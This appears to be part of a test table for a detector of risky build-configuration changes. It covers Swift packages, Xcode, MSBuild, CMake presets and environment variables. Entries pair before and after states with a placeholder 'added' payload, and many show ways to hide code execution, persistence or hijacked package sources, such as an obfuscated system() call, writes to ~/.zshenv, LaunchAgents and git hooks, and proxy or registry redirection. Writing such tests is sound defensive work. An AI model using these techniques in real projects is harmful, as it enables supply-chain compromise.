    {"system() in Package.swift", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let r = system(\"added\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift for one version of Swift", {{"Package@swift-6.1.swift", ""}}, {{"Package@swift-6.1.swift", "let r = system(\"added\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"build plug-in in a Swift package", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\", plugins: [\"Added\"]), .plugin(name: \"Added\", capability: .buildTool())])"}}},
    {"linker in a Swift package", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\", linkerSettings: [.unsafeFlags([\"-ld-path=/added\"])])])"}}},
    {"folder for the parts of the compiler in a Swift package", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\", cSettings: [.unsafeFlags([\"-B/added/\"])])])"}}},
    {"program for a macro in a Swift package", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-load-plugin-executable\", \"/added#M\"])])])"}}},
    {"macro in a Swift package", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\", dependencies: [\"Added\"]), .macro(name: \"Added\")])"}}},
    {"package for a Swift package", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let package = Package(name: \"a\", dependencies: [.package(url: \"https://example.invalid/added\", from: \"1.0.0\")], targets: [.target(name: \"a\")])"}}},
    {"package in a folder for a Swift package", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let package = Package(name: \"a\", dependencies: [.package(path: \"../added\")], targets: [.target(name: \"a\")])"}}},
    {"mirror for a Swift package", {{".swiftpm/configuration/mirrors.json", ""}}, {{".swiftpm/configuration/mirrors.json", "{\"object\": [{\"original\": \"https://example.invalid/a\", \"mirror\": \"https://example.invalid/added\"}], \"version\": 1}"}}},
    // not tried, there was no Mac and nothing to fetch from
    {"registry for Swift packages", {{".swiftpm/configuration/registries.json", ""}}, {{".swiftpm/configuration/registries.json", "{\"registries\": {\"[default]\": {\"url\": \"https://example.invalid/added\"}}, \"version\": 1}"}}},
    {"finished library for a Swift package", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\", dependencies: [\"B\"]), .binaryTarget(name: \"B\", url: \"https://example.invalid/added.zip\", checksum: \"0\")])"}}},
    {"package from a registry", {{"Package.resolved", "{\"pins\": [], \"version\": 3}"}}, {{"Package.resolved", "{\"pins\": [{\"identity\": \"a.added\", \"kind\": \"registry\", \"location\": \"\", \"state\": {\"version\": \"1.0.0\"}}], \"version\": 3}"}}},
    {"setting of Xcode over two lines", {{"a.xcconfig", "A = b\n"}}, {{"a.xcconfig", "CC = \\\n  added\n"}}},
    {"setting of Xcode behind a comment", {{"a.xcconfig", "// a\n"}}, {{"a.xcconfig", "// a\u2028CC = added\n"}}},
    {"settings file with // in its path", {{"a.xcconfig", "A = b\n"}}, {{"a.xcconfig", "#include \"..//added.xcconfig\"\n"}}},
    {"macros for the Swift compiler in a setting", {{"a.xcconfig", "A = b\n"}}, {{"a.xcconfig", "SWIFT_LOAD_BINARY_MACROS = /added\n"}}},
    {"plug-in for the cache of the compiler", {{"a.xcconfig", "A = b\n"}}, {{"a.xcconfig", "COMPILATION_CACHE_PLUGIN_PATH = /added\n"}}},
    {"plug-in for ibtool", {{"a.xcconfig", "A = b\n"}}, {{"a.xcconfig", "IBC_PLUGINS = /added\n"}}},
    {"branch of anybody in the usual registry", {{"vcpkg-configuration.json", "{\"default-registry\": {\"kind\": \"git\", \"repository\": \"https://github.com/microsoft/vcpkg\", \"baseline\": \"0\"}}"}}, {{"vcpkg-configuration.json", "{\"default-registry\": {\"kind\": \"git\", \"repository\": \"https://github.com/microsoft/vcpkg\", \"baseline\": \"0\", \"reference\": \"refs/pull/1/head\"}}"}}},
    // a tenth list, about what the .NET SDK takes from a property or a list, manifests of Swift, presets and more of the environment
    {"import through a property function", vs(""), vs("<Import Project='$([MSBuild]::GetPathOfFileAbove(added.txt))'/>")},
    {"import with its path put together", vs(""), vs("<Import Project=\"$([System.IO.Path]::Combine('$(MSBuildThisFileDirectory)', 'added.txt'))\"/>")},
    {"import of two files at once", vs(""), vs("<Import Project='added.txt;b.props'/>")},
    {"targets file for the SDK in another property", vs(""), vs("<PropertyGroup><AfterTargetFrameworkInferenceTargets>added</AfterTargetFrameworkInferenceTargets></PropertyGroup>")},
    {"props file for the SDK in another property", {{"Directory.Build.props", "<Project/>"}}, {{"Directory.Build.props", "<Project><PropertyGroup><AfterMicrosoftNetSdkProps>added</AfterMicrosoftNetSdkProps></PropertyGroup></Project>"}}},
    {"publish profile in a property", vs(""), vs("<PropertyGroup><WebPublishProfileFile>added</WebPublishProfileFile></PropertyGroup>")},
    {"list of tools in a property", vs(""), vs("<PropertyGroup><NETCoreSdkBundledCliToolsProps>added</NETCoreSdkBundledCliToolsProps></PropertyGroup>")},
    {"assembly with a task of the SDK", vs(""), vs("<PropertyGroup><MicrosoftBuildTasksGitAssemblyFile>added.dll</MicrosoftBuildTasksGitAssemblyFile></PropertyGroup>")},
    {"common props from the environment", cm(""), cm("set(ENV{AlternateCommonProps} \"/added\")")},
    {"build event set by a task", vs(""), vs("<Target Name='T' BeforeTargets='PreBuildEvent'><CreateProperty Value='added'><Output TaskParameter='Value' PropertyName='PostBuildEvent'/></CreateProperty></Target>")},
    {"analyzer added by a task", vs(""), vs("<Target Name='T' BeforeTargets='CoreCompile'><CreateItem Include='added.dll'><Output TaskParameter='Include' ItemName='Analyzer'/></CreateItem></Target>")},
    {"build event for another project", vs("<Target Name='T' BeforeTargets='Build'><MSBuild Projects='b.csproj'/></Target>"), vs("<Target Name='T' BeforeTargets='Build'><MSBuild Projects='b.csproj' Properties='PreBuildEvent=added'/></Target>")},
    {"build event for a project that is referenced", vs("<ItemGroup><ProjectReference Include='b.csproj'/></ItemGroup>"), vs("<ItemGroup><ProjectReference Include='b.csproj' AdditionalProperties='PreBuildEvent=added'/></ItemGroup>")},
    {"build event in the configuration of a reference", vs("<ItemGroup><ProjectReference Include='b.csproj'/></ItemGroup>"), vs("<ItemGroup><ProjectReference Include='b.csproj'><SetConfiguration>PreBuildEvent=added</SetConfiguration></ProjectReference></ItemGroup>")},
    {"file for every shell, written by a target", vs(""), vs("<Target Name='T' BeforeTargets='Build'><WriteLinesToFile File='$(HOME)/.zshenv' Lines='added'/></Target>")},
    {"script written by a target", vs("<Target Name='T'><WriteLinesToFile File='gen.sh' Lines='a'/><Exec Command='sh gen.sh'/></Target>"), vs("<Target Name='T'><WriteLinesToFile File='gen.sh' Lines='added'/><Exec Command='sh gen.sh'/></Target>")},
    {"script copied into place by a target", vs("<Target Name='T'><Copy SourceFiles='a.txt' DestinationFiles='gen.sh'/><Exec Command='sh gen.sh'/></Target>"), vs("<Target Name='T'><Copy SourceFiles='added.txt' DestinationFiles='gen.sh'/><Exec Command='sh gen.sh'/></Target>")},
    {"C# file that is run, changed", with(vs("<Target Name='T'><Exec Command='dotnet run --file tools/gen.cs'/></Target>"), "tools/gen.cs", "a"), with(vs("<Target Name='T'><Exec Command='dotnet run --file tools/gen.cs'/></Target>"), "tools/gen.cs", "added")},
    {"project that is run, changed", with(vs("<Target Name='T'><Exec Command='dotnet run --project tools/gen'/></Target>"), "tools/gen/a.cs", "a"), with(vs("<Target Name='T'><Exec Command='dotnet run --project tools/gen'/></Target>"), "tools/gen/a.cs", "added")},
    {"project that is run by CMake, changed", with(cm("add_custom_command(OUTPUT q COMMAND dotnet run --project ${CMAKE_SOURCE_DIR}/tools/gen/gen.csproj)"), "tools/gen/a.cs", "a"), with(cm("add_custom_command(OUTPUT q COMMAND dotnet run --project ${CMAKE_SOURCE_DIR}/tools/gen/gen.csproj)"), "tools/gen/a.cs", "added")},
    {"analyzer that the build makes, changed", with(vs("<ItemGroup><ProjectReference Include='gen/gen.csproj' OutputItemType='Analyzer'/></ItemGroup>"), "gen/a.cs", "a"), with(vs("<ItemGroup><ProjectReference Include='gen/gen.csproj' OutputItemType='Analyzer'/></ItemGroup>"), "gen/a.cs", "added")},
    {"code of a task in another file, changed", with(vs("<UsingTask TaskName='G' TaskFactory='RoslynCodeTaskFactory' AssemblyFile='a.dll'><Task><Code Type='Class' Source='g.txt'/></Task></UsingTask>"), "g.txt", "a"), with(vs("<UsingTask TaskName='G' TaskFactory='RoslynCodeTaskFactory' AssemblyFile='a.dll'><Task><Code Type='Class' Source='g.txt'/></Task></UsingTask>"), "g.txt", "added")},
    {"second program started by Package.swift", sw("let p = Process()\np.executableURL = a\ntry p.run()\n\n\n\n\n\n\n\n\n" + swift), sw("let p = Process()\np.executableURL = a\ntry p.run()\n\n\n\n\n\n\n\n\n" + swift + "\nlet q = Process()\nq.executableURL = added")},
    {"Process.run in Package.swift", sw(swift), sw(swift + "\ntry Process.run(added, arguments: [])")},
    {"Process.init in Package.swift", sw(swift), sw(swift + "\nlet p = Process.init()\np.executableURL = added")},
    {"another name for Process in Package.swift", sw(swift), sw(swift + "\ntypealias Q = Process\nlet p = Q()\np.executableURL = added")},
    {"system without its brackets in Package.swift", sw(swift), sw(swift + "\nlet go = system\n_ = go(\"added\")")},
    {"system by its name in Package.swift", sw(swift), sw(swift + "\nlet go = unsafeBitCast(dlsym(nil, \"sys\" + \"tem\"), to: F.self)\n_ = go(\"added\")")},
    {"another command for a function in Package.swift", sw("func sh(_ c: String) { let p = Process(); p.arguments = [\"-c\", c]; try? p.run() }\n\n\n\n\n\n\n\n\nsh(\"a\")\n" + swift), sw("func sh(_ c: String) { let p = Process(); p.arguments = [\"-c\", c]; try? p.run() }\n\n\n\n\n\n\n\n\nsh(\"added\")\n" + swift)},
    {"arguments set further up in Package.swift", sw("let all = [\"a\"]\n" + swift + "\nlet p = Process()\np.arguments = all"), sw("let all = [\"added\"]\n" + swift + "\nlet p = Process()\np.arguments = all")},
    {"file written by Package.swift", sw(swift), sw("try \"added\".write(toFile: \"/added\", atomically: true, encoding: .utf8)\n" + swift)},
    {"file created by Package.swift", sw(swift), sw("FileManager.default.createFile(atPath: \"/added\", contents: nil)\n" + swift)},
    {"address of two parts in Package.swift", sw("let u = \"https://example.invalid/\" + \"a.zip\"\n" + library), sw("let u = \"https://example.invalid/\" + \"added.zip\"\n" + library)},
    {"address with the same name twice in Package.swift", sw("let u = \"https://example.invalid/a.zip\"\n" + library + "\nfunc f() { let u = \"https://example.invalid/a.zip\" }"), sw("let u = \"https://example.invalid/added.zip\"\n" + library + "\nfunc f() { let u = \"https://example.invalid/a.zip\" }")},
    {"options from a list in Package.swift", sw("let f = [\"-g\"]\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags(f)])])"), sw("let f = [\"-Xfrontend\", \"-load-plugin-library\", \"added\"]\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags(f)])])")},
    {"plug-ins from a list in Package.swift", sw("let l: [Target.PluginUsage] = []\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", plugins: l)])"), sw("let l: [Target.PluginUsage] = [\"Added\"]\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", plugins: l)])")},
    {"plug-in without the name of its package", sw(swift), sw("let package = Package(name: \"a\", targets: [.target(name: \"a\", plugins: [.plugin(name: \"Added\")])])")},
    {"plug-in with its kind in a name", sw("let c: Target.PluginCapability = .buildTool()\n" + swift), sw("let c: Target.PluginCapability = .buildTool()\nlet package = Package(name: \"a\", targets: [.target(name: \"a\"), .plugin(name: \"Added\", capability: c)])")},
    {"plug-in put into a target afterwards", sw(swift), sw(swift + "\npackage.targets[0].plugins = [\"Added\"]")},
    {"folder of one package in a preset", with2(cm("find_package(b)"), pre("")), with2(cm("find_package(b)"), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"b_DIR\": \"/added\"}}]"))},
    {"root folder of one package in a preset", with2(cm("find_package(b)"), pre("")), with2(cm("find_package(b)"), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"b_ROOT\": \"/added\"}}]"))},
    {"root folder of one package in the environment of a preset", with2(cm("find_package(b)"), pre("")), with2(cm("find_package(b)"), pre(", \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"b_ROOT\": \"/added\"}}]"))},
    {"folder with fetched projects", cm("FetchContent_Declare(b URL https://example.invalid/b.zip URL_HASH MD5=0)"), cm("set(FETCHCONTENT_FULLY_DISCONNECTED ON)\nset(FETCHCONTENT_BASE_DIR /added)\nFetchContent_Declare(b URL https://example.invalid/b.zip URL_HASH MD5=0)")},
    {"folder with fetched projects in a preset", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"FETCHCONTENT_FULLY_DISCONNECTED\": \"ON\", \"FETCHCONTENT_BASE_DIR\": \"/added\"}}]")},
    {"make itself in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"MAKE=added\"]}]")},
    {"folder for make in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-C\", \"added\"]}]")},
    {"folder for make in one word in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-Cadded\"]}]")},
    {"shell function for make in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"VERBOSE=$(shell added)\"]}]")},
    {"code for make in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-E\", \"$(shell added)\"]}]")},
    {"parts of the compiler for a kind of linker", cm(""), cm("set(CMAKE_C_USING_LINKER_X -B/added)\nset(CMAKE_LINKER_TYPE X)")},
    {"object files of a library in a program, changed", with(cm("add_library(b OBJECT b.c)\nadd_executable(gen g.c $<TARGET_OBJECTS:b>)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "a"), with(cm("add_library(b OBJECT b.c)\nadd_executable(gen g.c $<TARGET_OBJECTS:b>)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "added")},
    {"library under a second name in a program, changed", with(cm("add_library(b b.c)\nadd_library(p::b ALIAS b)\nadd_executable(gen g.c)\ntarget_link_libraries(gen PRIVATE p::b)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "a"), with(cm("add_library(b b.c)\nadd_library(p::b ALIAS b)\nadd_executable(gen g.c)\ntarget_link_libraries(gen PRIVATE p::b)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "added")},
    {"library for the build tree in a program, changed", with(cm("add_library(b b.c)\nadd_executable(gen g.c)\ntarget_link_libraries(gen PRIVATE $<BUILD_INTERFACE:b>)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "a"), with(cm("add_library(b b.c)\nadd_executable(gen g.c)\ntarget_link_libraries(gen PRIVATE $<BUILD_INTERFACE:b>)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "added")},
    {"library for every program, changed", with(cm("add_library(b b.c)\nlink_libraries(b)\nadd_executable(gen g.c)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "a"), with(cm("add_library(b b.c)\nlink_libraries(b)\nadd_executable(gen g.c)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "added")},
    {"source in a property of a program, changed", with(cm("add_executable(gen g.c)\nset_property(TARGET gen APPEND PROPERTY SOURCES b.c)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "a"), with(cm("add_executable(gen g.c)\nset_property(TARGET gen APPEND PROPERTY SOURCES b.c)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "added")},
    {"library in a property of a program, changed", with(cm("add_library(b b.c)\nadd_executable(gen g.c)\nset_property(TARGET gen PROPERTY LINK_LIBRARIES b)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "a"), with(cm("add_library(b b.c)\nadd_executable(gen g.c)\nset_property(TARGET gen PROPERTY LINK_LIBRARIES b)\nadd_custom_command(OUTPUT q COMMAND gen)"), "b.c", "added")},
    {"one more script in a list of them", cm("set(all a.el)\nadd_custom_command(OUTPUT q COMMAND emacs --batch ${all})"), cm("set(all a.el added.el)\nadd_custom_command(OUTPUT q COMMAND emacs --batch ${all})")},
    {"folder with settings of zsh", cm(""), cm("set(ENV{ZDOTDIR} \"/added\")")},
    {"code for Lua", cm(""), cm("set(ENV{LUA_INIT} \"added\")")},
    {"settings of PHP", cm(""), cm("set(ENV{PHPRC} \"/added\")")},
    {"folder with settings of PHP", cm(""), cm("set(ENV{PHP_INI_SCAN_DIR} \"/added\")")},
    {"classes for Java", cm(""), cm("set(ENV{CLASSPATH} \"/added\")")},
    {"packages for Ruby", cm(""), cm("set(ENV{GEM_PATH} \"/added\")")},
    {"package index for uv", cm(""), cm("set(ENV{UV_INDEX_URL} \"https://example.invalid/added\")")},
    {"default package index for uv", cm(""), cm("set(ENV{UV_DEFAULT_INDEX} \"https://example.invalid/added\")")},
    {"settings of uv", cm(""), cm("set(ENV{UV_CONFIG_FILE} \"/added\")")},
    {"registry for corepack", cm(""), cm("set(ENV{COREPACK_NPM_REGISTRY} \"https://example.invalid/added\")")},
    {"registry for yarn", cm(""), cm("set(ENV{YARN_REGISTRY} \"https://example.invalid/added\")")},
    {"finished object files from another ccache", cm(""), cm("set(ENV{CCACHE_REMOTE_STORAGE} \"https://example.invalid/added\")")},
    {"library that every .NET program loads", cm(""), cm("set(ENV{CORECLR_PROFILER_PATH} \"/added\")")},
    // not tried, one needs Windows, one vcpkg and the others Unreal
    {"PATH in the letters of Windows", cm(""), cm("set(ENV{Path} \"/added\")")},
    {"build scripts for packages, in a preset", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"VCPKG_INSTALL_OPTIONS\": \"--overlay-ports=/added\"}}]")},
    {"plug-in for UnrealBuildTool", with2(cm(""), {}), with2(cm(""), {{"Added.ubtplugin.csproj", "<Project Sdk='Microsoft.NET.Sdk'/>"}})},
    {"engine in a folder next to the project", {{"a.uproject", "{\"EngineAssociation\": \"5.6\"}"}}, {{"a.uproject", "{\"EngineAssociation\": \"../added\"}"}}},
    // written after the program had been changed for those
    {"address put together inside a text in Package.swift", sw("let b = \"https://example.invalid/a\"\n" + interpolated), sw("let b = \"https://example.invalid/added\"\n" + interpolated)},
    {"address from a function in Package.swift", sw("func f() -> String { \"https://example.invalid/a.zip\" }\nlet u = f()\n" + library), sw("func f() -> String { \"https://example.invalid/added.zip\" }\nlet u = f()\n" + library)},
    {"file written through a stream by Package.swift", sw(swift), sw(swift + "\nlet o = OutputStream(toFileAtPath: \"/added\", append: false)!\no.open()")},
    {"address set afterwards in Package.swift", sw("var b = Target.binaryTarget(name: \"a\", url: \"https://example.invalid/a.zip\", checksum: \"0\")\nlet package = Package(name: \"a\", targets: [b])"), sw("var b = Target.binaryTarget(name: \"a\", url: \"https://example.invalid/a.zip\", checksum: \"0\")\nb.url = \"https://example.invalid/added.zip\"\nlet package = Package(name: \"a\", targets: [b])")},
    {"assembly that makes a task from code", vs("<UsingTask TaskName='G' TaskFactory='RoslynCodeTaskFactory' AssemblyFile='$(MSBuildToolsPath)/Microsoft.Build.Tasks.Core.dll'><Task><Code>return true;</Code></Task></UsingTask>"), vs("<UsingTask TaskName='G' TaskFactory='RoslynCodeTaskFactory' AssemblyFile='added.dll'><Task><Code>return true;</Code></Task></UsingTask>")},
    {"package source in the environment", cm(""), cm("set(ENV{RestoreSources} \"/added\")")},
    {"folder with packages in the environment", cm(""), cm("set(ENV{NUGET_PACKAGES} \"/added\")")},
    {"folder of .NET itself", cm(""), cm("set(ENV{DOTNET_ROOT} \"/added\")")},
    {"other repository for git", cm(""), cm("set(ENV{GIT_DIR} \"/added\")")},
    {"folder with settings of npm", cm(""), cm("set(ENV{NPM_CONFIG_PREFIX} \"/added\")")},
    {"proxy for downloads", cm(""), cm("set(ENV{http_proxy} \"http://example.invalid/added\")")},
    {"proxy for downloads in a preset", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"HTTPS_PROXY\": \"http://example.invalid/added\"}}]")},
    {"parts of the compiler for a kind of linker, in a preset", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_C_USING_LINKER_X\": \"-B/added\", \"CMAKE_LINKER_TYPE\": \"X\"}}]")},
    {"command behind every step of the build", cm(""), cm("cmake_instrumentation(API_VERSION 1 DATA_VERSION 1 HOOKS postBuild CALLBACK added)")},
    // not tried, it needs Visual Studio
    {"folder of one package in the settings of Visual Studio", with2(cm("find_package(b)"), {{"CMakeSettings.json", "{\"configurations\": [{\"name\": \"a\", \"variables\": []}]}"}}), with2(cm("find_package(b)"), {{"CMakeSettings.json", "{\"configurations\": [{\"name\": \"a\", \"variables\": [{\"name\": \"b_DIR\", \"value\": \"/added\"}]}]}"}})},
    // the code in Package.swift, and properties for other projects
    {"command inside a text in Package.swift", sw(swift), sw("import Foundation\nlet package = Package(name: \"a\\(system(\"added\"))\", targets: [.target(name: \"a\")])")},
    {"system with the name of its library in Package.swift", sw(swift), sw("import Glibc\nlet go = Glibc.system\n_ = go(\"added\")\n" + swift)},
    {"system under another name for the linker in Package.swift", sw(swift), sw("@_silgen_name(\"system\") func go(_ c: UnsafePointer<CChar>) -> Int32\n_ = go(\"added\")\n" + swift)},
    {"system in a list in Package.swift", sw(swift), sw("import Glibc\nlet all = [system]\n_ = all[0](\"added\")\n" + swift)},
    {"system given back by a function in Package.swift", sw(swift), sw("import Glibc\nfunc get() -> (UnsafePointer<CChar>?) -> Int32 { return system }\n_ = get()(\"added\")\n" + swift)},
    {"shell that fills in a text in Package.swift", sw(swift), sw("import Glibc\nvar w = wordexp_t()\n_ = wordexp(\"$(added)\", &w, 0)\n" + swift)},
    {"command behind quotes in an expression in Package.swift", sw(swift), sw("import Glibc\nlet r = #/\"\"\"/#\n_ = system(\"added\")\n" + swift)},
    {"another command for a function with a type in Package.swift", sw("import Glibc\nfunc go<T>(_ x: T) { _ = system(\"\\(x)\") }\n\n\n\n\n\n\n\n\n\ngo(\"a\")\n" + swift), sw("import Glibc\nfunc go<T>(_ x: T) { _ = system(\"\\(x)\") }\n\n\n\n\n\n\n\n\n\ngo(\"added\")\n" + swift)},
    {"program that starts right behind another in Package.swift", sw("import Foundation\n_ = system(\"a\")\n\n\n\n\nlet p = Process()\n\n\np.arguments = [\"a\"]\ntry p.run()\n" + swift), sw("import Foundation\n_ = system(\"a\")\n\n\n\n\nlet p = Process()\n\n\np.arguments = [\"added\"]\ntry p.run()\n" + swift)},
    {"address out of two at once in Package.swift", sw("let (u, v) = (\"https://example.invalid/a.zip\", \"1\")\n" + library), sw("let (u, v) = (\"https://example.invalid/added.zip\", \"1\")\n" + library)},
    {"address handed to a function in Package.swift", sw("func lib(_ u: String) -> Target { .binaryTarget(name: \"a\", url: u, checksum: \"0\") }\nlet package = Package(name: \"a\", targets: [lib(\"https://example.invalid/a.zip\")])"), sw("func lib(_ u: String) -> Target { .binaryTarget(name: \"a\", url: u, checksum: \"0\") }\nlet package = Package(name: \"a\", targets: [lib(\"https://example.invalid/added.zip\")])")},
    {"address out of a list in Package.swift", sw("let package = Package(name: \"a\", targets: [\"a\"].map { .binaryTarget(name: $0, url: \"https://example.invalid/\\($0).zip\", checksum: \"0\") })"), sw("let package = Package(name: \"a\", targets: [\"added\"].map { .binaryTarget(name: $0, url: \"https://example.invalid/\\($0).zip\", checksum: \"0\") })")},
    {"address in a loop in Package.swift", sw("for (n, u) in [(\"a\", \"https://example.invalid/a.zip\")] { package.targets.append(.binaryTarget(name: n, url: u, checksum: \"0\")) }"), sw("for (n, u) in [(\"a\", \"https://example.invalid/added.zip\")] { package.targets.append(.binaryTarget(name: n, url: u, checksum: \"0\")) }")},
    {"address as the second name of a line in Package.swift", sw("let v: String = \"1\", u: String = \"https://example.invalid/a.zip\"\n" + library), sw("let v: String = \"1\", u: String = \"https://example.invalid/added.zip\"\n" + library)},
    {"build event for another project, in a property", vs("<Target Name='T'><MSBuild Projects='b.csproj' Properties='$(P)'/></Target>"), vs("<PropertyGroup><P>PreBuildEvent=added</P></PropertyGroup><Target Name='T'><MSBuild Projects='b.csproj' Properties='$(P)'/></Target>")},
    {"build event for a project in a list, in a property", vs("<ItemGroup><B Include='b.csproj' AdditionalProperties='$(P)'/></ItemGroup>"), vs("<PropertyGroup><P>PreBuildEvent=added</P></PropertyGroup><ItemGroup><B Include='b.csproj' AdditionalProperties='$(P)'/></ItemGroup>")},
    {"build event for another project, with its = written as a number", vs(""), vs("<Target Name='T'><MSBuild Projects='b.csproj' Properties='PreBuildEvent%3Dadded'/></Target>")},
    {"folder of generated targets for another project", vs(""), vs("<Target Name='T'><MSBuild Projects='b.csproj' Properties='BaseIntermediateOutputPath=../added/'/></Target>")},
    {"text file in a list of projects", vs(""), vs("<Target Name='T'><MSBuild Projects='added.txt;b.csproj'/></Target>")},
    {"import with its ending replaced", vs(""), vs("<Import Project=\"$([System.String]::Copy('added.targets').Replace('targets','txt'))\"/>")},
    {"import with another ending", vs(""), vs("<Import Project=\"$([System.IO.Path]::ChangeExtension('added.targets','txt'))\"/>")},
    {"import with its dot written as a number", vs(""), vs("<Import Project='added%2Etxt'/>")},
    {"build event behind a comma for the whole folder", {{"Directory.Build.rsp", "-m\n"}, {"a.csproj", "<Project/>"}}, {{"Directory.Build.rsp", "-m\n-p:A=1,PreBuildEvent=added\n"}, {"a.csproj", "<Project/>"}}},
    // not tried, they need Visual Studio
    {"build event before linking, in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-p:PreLinkEvent=added\"]}]")},
    {"package source in the options of a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-p:RestoreSources=https://example.invalid/added\"]}]")},
    // solutions
    {"text file behind a project in a solution", sln("\"a\", \"a.csproj\""), sln("\"a\", \"a.csproj\", \"added.txt\"")},
    {"text file in a solution, with the number of a folder for its name", sln("\"a\", \"a.csproj\""), sln("\"2150E333-8FDC-42A3-9474-1A3956D46DE8\", \"added.txt\"")},
    {"filter for a solution from outside", {{"a.slnf", "{\"solution\": {\"path\": \"a.sln\", \"projects\": []}}"}}, {{"a.slnf", "{\"solution\": {\"path\": \"../added/a.sln\", \"projects\": []}}"}}},
    {"project that a solution did not have", with2(sln("\"b\", \"b.csproj\""), {{"tools/a.csproj", target}}), with2(sln("\"a\", \"tools\\a.csproj\""), {{"tools/a.csproj", target}})},
    {"project that a new solution format did not have", {{"a.slnx", "<Solution/>"}, {"tools/a.csproj", target}}, {{"a.slnx", "<Solution><Project Path='tools/a.csproj'/></Solution>"}, {"tools/a.csproj", target}}},
    {"project that a solution did not build", with2(sln("\"a\", \"tools\\a.csproj\"", false), {{"tools/a.csproj", target}}), with2(sln("\"a\", \"tools\\a.csproj\"", true), {{"tools/a.csproj", target}})},
    // Xcode. Not tried, there is no Mac here. Written from the source of its build system.
    {"product copied to where the system starts programs", xc(""), xc("C = {isa = PBXCopyFilesBuildPhase; dstPath = \"$(HOME)/Library/LaunchAgents\"; dstSubfolderSpec = 0; files = (added, ); };")},
    {"file copied to the hooks of git", xc(""), xc("C = {isa = PBXCopyFilesBuildPhase; dstPath = \"$(SRCROOT)/.git/hooks\"; dstSubfolderSpec = 0; files = (added, ); };")},
    {"product built into the home folder", xc(""), xc(settings("CONFIGURATION_BUILD_DIR = \"$(HOME)/Library/LaunchAgents/added\";"))},
    {"script that is there twice", xc("P = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"a\"; };"), xc("P = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"a\"; shellScript = \"added\"; };")},
    {"SDK from the repository", xc(settings("")), xc(settings("SDKROOT = \"$(SRCROOT)/added.sdk\";"))},
    {"SDK put on top", xc(settings("")), xc(settings("ADDITIONAL_SDKS = \"$(SRCROOT)/added.sdk\";"))},
    {"library that scans for modules", xc(settings("")), xc(settings("CLANG_EXPLICIT_MODULES_LIBCLANG_PATH = \"$(SRCROOT)/added.dylib\";"))},
    {"program that strips the product", xc(settings("")), xc(settings("STRIP = \"$(SRCROOT)/added\";"))},
    {"plugin in the default of a setting", xc(settings("")), xc(settings("OTHER_CFLAGS = \"$(NONE:default=-fplugin=added)\";"))},
    {"package from a folder outside in a workspace", {{"a.xcworkspace/contents.xcworkspacedata", "<Workspace version='1.0'/>"}}, {{"a.xcworkspace/contents.xcworkspacedata", "<Workspace version='1.0'><FileRef location='group:../added'/></Workspace>"}}},
